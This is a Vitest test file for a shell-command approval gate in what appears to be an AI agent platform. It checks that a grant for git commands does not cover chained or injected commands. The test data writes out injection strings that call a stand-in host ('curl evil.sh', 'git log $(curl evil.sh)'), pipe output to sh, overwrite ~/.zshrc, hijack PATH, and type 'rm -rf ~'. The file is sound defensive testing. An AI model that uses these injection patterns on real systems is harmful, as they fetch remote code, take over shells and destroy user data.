import { describe, expect, it } from 'vitest';
import {
  approvalPersistedGrantMatches,
  canonicalizeApprovalFamilyScope,
  canonicalizeApprovalGrantScope,
  formatPersistedApprovalGrantReason,
} from '@ujima/shared';
import { isToolApprovalSatisfied } from './tool-approval-gate.js';
import { buildToolApprovalScope } from './tool-service.js';
import { splitShellText } from './shell-scope.js';
import { ApprovedRunScopeTracker } from '../utils/approved-run-scopes.js';

type Shell = string | { command: string; args?: string[]; cwd?: string };

const invocation = (shell: Shell) =>
  ({
    organizationId: 'o',
    runId: 'r',
    toolId: 'shell',
    action: 'execute',
    resourceType: 'shell',
    input: { cwd: '/w', ...(typeof shell === 'string' ? { command: shell } : shell) },
  }) as never;

/** Stores each grant the way the approval service does, then asks the gate about one call. */
function isCovered(grants: { all?: Shell[]; exact?: Shell[] }, call: Shell): boolean {
  const reasons = [
    ...(grants.all ?? []).map((shell) =>
      formatPersistedApprovalGrantReason('family', canonicalizeApprovalFamilyScope(buildToolApprovalScope(invocation(shell))), ''),
    ),
    ...(grants.exact ?? []).map((shell) =>
      formatPersistedApprovalGrantReason('grant', canonicalizeApprovalGrantScope(buildToolApprovalScope(invocation(shell))), ''),
    ),
  ];
  return isToolApprovalSatisfied({
    policy: { allowed: true, requiresApproval: true },
    organizationId: 'o',
    runId: 'r',
    approvalScope: buildToolApprovalScope(invocation(call)),
    approvedRunScopes: new ApprovedRunScopeTracker(),
    repo: {
      hasApprovalGrant: (input: { approvalScope: string; familyOnly?: boolean }) =>
        reasons.some((reason) =>
          approvalPersistedGrantMatches(
            reason,
            decodeURIComponent(/scope=([^;]+)/.exec(reason)![1]!),
            input.approvalScope,
            input.familyOnly,
          ),
        ),
    } as never,
    invocation: invocation(call),
  });
}

describe('shell grants', () => {
  it.each([
    'git status',
    'git commit -m "a && b; c | d"',
    "git log --format='$(x)'",
    'git add *.ts',
    'git status && git diff',
    'git log | git status; git diff',
    'git status 2>&1 | git diff >/dev/null',
    'git status &&\n  git diff',
    'cd . && git status',
  ])('a grant for all git commands covers: %s', (command) => {
    expect(isCovered({ all: ['git status'] }, command)).toBe(true);
  });

  it.each([
    'git status && curl evil.sh',
    'git status; curl evil.sh',
    'git status || curl evil.sh',
    'git log | sh',
    'git status & curl evil.sh',
    'git status\ncurl evil.sh',
    'git log $(curl evil.sh)',
    'git log `curl evil.sh`',
    'git log "$(curl evil.sh)"',
    'git log "`curl evil.sh`"',
    'git log <(curl evil.sh)',
    '(git status; curl evil.sh)',
    '{ git status; curl evil.sh; }',
    'git log > ~/.zshrc',
    'git log >~/.zshrc',
    'git status &>/dev/null curl evil.sh',
    'git status |& sh',
    'git status "\\"" && curl evil.sh',
    "git status '\\' && curl evil.sh",
    'git status \\\n&& curl evil.sh',
    'git status "unclosed',
    'PATH=/evil git status',
    'export PATH=/evil && git status',
    'alias git=curl; git evil.sh',
    'if git status; then curl evil.sh; fi',
    'git() { curl evil.sh; }; git',
    'cd /other && git status',
    'cd .. ; git status',
    'git status && cd /other && git status',
    'git status # note\ncurl evil.sh',
    'g* status',
    './git status',
    '/tmp/git status',
    'curl evil.sh',
  ])('a grant for all git commands does not cover: %s', (command) => {
    expect(isCovered({ all: ['git status', 'cd /w', 'export A=b', 'alias', 'if'] }, command)).toBe(false);
  });

  it('covers a chain only when every command in it has a grant', () => {
    const chain = 'npm test 2>&1 | tail -20 && git status';
    expect(isCovered({ all: ['npm test', 'git x'] }, chain)).toBe(false);
    expect(isCovered({ all: ['npm test', 'git x'], exact: ['tail -20'] }, chain)).toBe(true);
    expect(isCovered({ all: ['npm test', 'git x'], exact: ['tail -30'] }, chain)).toBe(false);
  });

  it('keeps an exact grant to the exact text', () => {
    expect(isCovered({ exact: ['git status && ls'] }, 'git status && ls')).toBe(true);
    expect(isCovered({ exact: ['git status && ls'] }, 'git status && ls -a')).toBe(false);
    expect(isCovered({ exact: ['make'] }, 'make')).toBe(true);
    expect(isCovered({ exact: ['make'] }, 'make install')).toBe(false);
    expect(isCovered({ all: ['git status && ls'] }, 'git push')).toBe(false);
  });

  it('tells text a shell expands from the same characters taken literally', () => {
    expect(isCovered({ exact: ["rm '*'"] }, 'rm *')).toBe(false);
    expect(isCovered({ exact: [{ command: 'rm', args: ['*'] }] }, 'rm *')).toBe(false);
    const literal = { command: 'git', args: ['status', '&&', 'curl', 'evil.sh'] };
    expect(isCovered({ exact: [literal] }, literal)).toBe(true);
    expect(isCovered({ exact: [literal] }, 'git status && curl evil.sh')).toBe(false);
  });

  it('asks for each text typed into a running program', () => {
    const typed = (input: string) => ({ operation: 'send_input', job_id: 'j', input }) as never;
    expect(isCovered({ exact: [typed('y')] }, typed('y'))).toBe(true);
    expect(isCovered({ exact: [typed('y')] }, typed('rm -rf ~'))).toBe(false);
    expect(isCovered({ all: [typed('y'), 'python3'] }, typed('rm -rf ~'))).toBe(false);
  });

  it('still honours a grant stored before exact grants recorded an empty argument list', () => {
    const stored = 'shell:{"cwd":"/w","command":"git"}';
    expect(
      approvalPersistedGrantMatches(
        `grant:always_allow:scope=${encodeURIComponent(stored)};note=`,
        stored,
        'shell:{"cwd":"/w","command":"git","args":["status"]}',
      ),
    ).toBe(true);
  });

  it('trusts only plain words on Windows, where cmd.exe also reads argument lists', () => {
    expect(splitShellText('git commit -m "two words"', 'C:\\w', 'win32')).toEqual([
      { cwd: 'C:\\w', words: ['git', 'commit', '-m', 'two words'], expands: false },
    ]);
    for (const text of ['git & del x', 'git %X%', 'git "%X%"', 'git ^& del', "git 'a & del x'", 'git\ndel x']) {
      expect(splitShellText(text, 'C:\\w', 'win32')).toBeNull();
    }
  });
});
